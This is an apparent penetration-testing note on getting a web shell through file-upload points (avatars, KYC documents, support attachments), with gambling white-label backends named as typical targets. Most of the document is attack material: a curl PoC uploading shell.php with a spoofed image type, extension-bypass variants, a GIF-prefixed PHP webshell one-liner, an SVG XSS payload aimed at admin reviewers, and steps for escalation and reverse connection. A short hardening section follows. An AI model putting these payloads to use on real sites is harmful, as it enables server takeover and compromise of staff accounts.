---
title: Upload Point Getshell (Avatar / KYC Documents / Support Attachments)
cve: None (implementation flaw; combined with middleware parsing differences)
severity: critical
cvss: 9.0
product: Self-developed site upload points (common in gambling white-label and agent backends)
versions: Any
ports: 80, 443
keywords: upload, getshell, avatar, kyc, secondary rendering, double extension, svg xss
verified: false
sources: Compiled from public materials (business logic / implementation / configuration flaw class, no CVE; see references at end)
---

## Fingerprinting

- Upload points: avatars, real-name verification (KYC) documents, support IM attachments, campaign banners, deposit receipt screenshots;
- Returned direct links: `/uploads/2024/11/xxx.jpg`, `oss-cn-*/bucket/...`;
- Response contains `url`, `path`, `fileName` fields.

## Prerequisites

- Register an account (most sites allow avatar/document upload upon registration).
- Upload validation is frontend-only (bypass by tampering with the request) or only checks `Content-Type`.

## PoC

```bash
# 1) Directly executable extension (Content-Type spoofed as image)
curl -s -X POST http://target/api/upload/avatar \
  -H "Authorization: Bearer <token>" \
  -F "file=@shell.php;type=image/png;filename=shell.php"

# 2) Double extensions / case variants / special extensions (choose per middleware)
shell.php.jpg   shell.phtml   shell.pHp   shell.php%00.jpg   shell.php.  shell.php::

# 3) Image webshell (GIF89a prefix or real JPEG, PHP appended at tail)
printf 'GIF89a<?php system($_GET[c]);?>' > p.gif

# 4) SVG (triggers XSS when viewed by backend support/review staff, can hit admin panel)
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)"/>
```

First upload a plain `.txt` to confirm "whether it is accessible and whether the path is guessable", then switch extensions; some sites only perform **secondary rendering** (re-compressing images), in which case use a GIF header + comment segment, EXIF injection, or SVG instead.

## Exploitation Steps

1. Enumerate all upload points and record the returned path rules (`/uploads/yyyy/mm/` is guessable).
2. Decision order: executable extension → double extension/parsing differences → secondary rendering bypass → combine with existing LFI (image webshell).
3. After success, use `phpinfo`/`whoami` to confirm the execution identity; check `disable_functions` and `open_basedir`; when restricted by `open_basedir`, switch to writing files in the same directory or reverse connection.
4. Some sites store uploads in OSS bound to a custom domain (capable of parsing PHP) — more useful than a regular directory.
5. Cleanup after landing: delete your own files; include the filename and access URL in the report as evidence.

## Remediation and Mitigation (Hardening)

- Extension whitelist + server-side renaming (UUID) + store outside webroot or on a separate non-parsing domain.
- Validate magic bytes and re-encode images (GD/ImageMagick); always convert SVG to PNG or reject outright.
- Disable script parsing in upload directories (`location ~* /uploads/.*\.(php|jsp)$ { deny all; }`).
- Archive/compressed file uploads must guard against extraction path traversal (`zip slip`).

## References

- OWASP File Upload Cheat Sheet; WSTG-BUSL-09.
